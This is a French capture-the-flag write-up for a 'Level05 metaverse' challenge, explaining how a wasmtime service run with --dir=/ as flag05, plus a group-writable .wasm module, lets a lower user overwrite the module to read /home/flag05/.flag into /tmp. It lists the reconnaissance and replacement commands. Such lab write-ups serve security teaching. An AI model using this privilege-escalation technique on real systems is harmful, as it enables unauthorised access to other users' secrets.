# Level05 — metaverse : sandbox WASM cassé par wasmtime --dir=/

## Vulnérabilité
Le service metaverse (timer systemd, toutes les 30 s, User=flag05) exécute :
    wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm
`--dir=/` preopen TOUTE la racine et la confie au module WASM, qui tourne en
flag05. Un module WASM n'est sandboxé que dans la limite de ce que l'hôte lui
accorde → le bac à sable est annulé. Et metaverse.wasm est writable par le
groupe `metaverse`, dont level05 est membre → on réécrit le module.

## Étapes
1. `id` → groupe `metaverse` ; README "Code can be rewritten".
2. `ls -la /opt/snowcrash/level05/` → metaverse.wasm (664 groupe metaverse,
   modifiable) + metaverse.wat (source lisible).
3. `systemctl cat metaverse.service` → wasmtime --dir=/ ... en flag05 (timer 30 s).
4. `which wat2wasm` → présent → on peut compiler notre propre module.

## Exploit
Nouveau module WASM qui importe les fonctions WASI path_open/fd_read/fd_write
pour lire /home/flag05/.flag et l'écrire dans /tmp/flag05.txt (voir ex.wat) :
    wat2wasm /tmp/ex.wat -o /tmp/ex.wasm
    cp /tmp/ex.wasm /opt/snowcrash/level05/metaverse.wasm
    # attendre <= 30 s, puis :
    cat /tmp/flag05.txt
(ex.wat joint dans ce dossier.)